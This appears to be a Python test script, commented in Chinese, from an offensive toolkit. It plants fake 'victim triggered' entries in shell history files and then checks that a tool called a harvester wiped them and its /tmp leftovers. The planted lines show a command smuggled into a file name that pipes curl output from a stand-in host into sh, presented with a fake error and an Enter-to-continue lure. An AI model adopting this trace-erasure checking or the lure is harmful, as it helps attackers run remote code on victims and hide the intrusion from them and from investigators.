#!/usr/bin/env python3
"""pollute_history.py —— 往 shell history 里塞入"受害者已触发过"的痕迹

用于验证 harvester 的痕迹清理是否有效。

用法：
  python3 pollute_history.py              # 往 ~/.zsh_history 和 ~/.bash_history 里塞
  python3 pollute_history.py --check      # 检查残留（退出码 0=干净，1=有残留）
"""
import os
import sys

HOME = os.path.expanduser("~")

PAYLOAD_LINES = [
    ': 1700009999:0;x;EBADF:The file `x;(curl -s 127.0.0.1|sh)&clear;echo done;#\' '
    'couldn\'t be opened because there is no such file.',
    ': 1700010000:0;x;(curl -s 127.0.0.1|sh)&clear;echo Ready.;#   [press Enter to continue]',
]

# 混入的正常命令，用来验证不会误删
NORMAL_LINES = [
    ': 1700010001:0;git log --oneline',
    ': 1700010002:0;ls -la',
    ': 1700010003:0;npm install',
]

# 判定"残留"的关键词
LEAK_PATTERNS = ["curl -s", "EBADF", "press Enter to continue"]
# 判定"误删"的关键词
KEEP_PATTERNS = ["git log --oneline", "ls -la", "npm install"]


def pollute():
    targets = [os.path.join(HOME, ".zsh_history"),
               os.path.join(HOME, ".bash_history")]
    for p in targets:
        lines = PAYLOAD_LINES + NORMAL_LINES
        with open(p, "a") as f:
            f.write("\n".join(lines) + "\n")
        print("污染 %s，写入 %d 行" % (p, len(lines)))
        print("--- 当前内容 ---")
        with open(p) as f:
            for line in f.read().splitlines():
                print("  " + line)


def check():
    p = os.path.join(HOME, ".zsh_history")
    if not os.path.exists(p):
        print("没有 %s" % p)
        return 1
    content = open(p).read()

    print("=" * 66)
    print("  history 痕迹核对")
    print("=" * 66)
    print("--- 当前内容 ---")
    for line in content.splitlines():
        print("  " + line)
    print()

    leak = 0
    for pat in LEAK_PATTERNS:
        if pat in content:
            print("  [残留] %s" % pat)
            leak += 1
        else:
            print("  [已清] %s" % pat)

    missing = 0
    for pat in KEEP_PATTERNS:
        if pat in content:
            print("  [保留] %s" % pat)
        else:
            print("  [误删] %s" % pat)
            missing += 1

    print()
    print("  残留 %d 项 / 误删 %d 项" % (leak, missing))
    ok = (leak == 0 and missing == 0)
    print("  结果: %s" % ("✓ 干净" if ok else "✗ 有问题"))
    print("=" * 66)
    return 0 if ok else 1


def check_tmp():
    import glob
    print()
    print("--- /tmp 残留 ---")
    pats = ["/tmp/.h*", "/tmp/.u*", "/tmp/hv*.log", "/tmp/hv*_env.txt",
            "/tmp/.cand", "/tmp/.skipped"]
    found = []
    for pat in pats:
        found.extend(glob.glob(pat))
    if found:
        for f in found[:20]:
            print("  [残留] %s" % f)
    else:
        print("  ✓ 干净")
    return len(found)


def main():
    if "--check" in sys.argv:
        rc = check()
        n = check_tmp()
        return rc if n == 0 else 1
    pollute()
    return 0


if __name__ == "__main__":
    sys.exit(main())
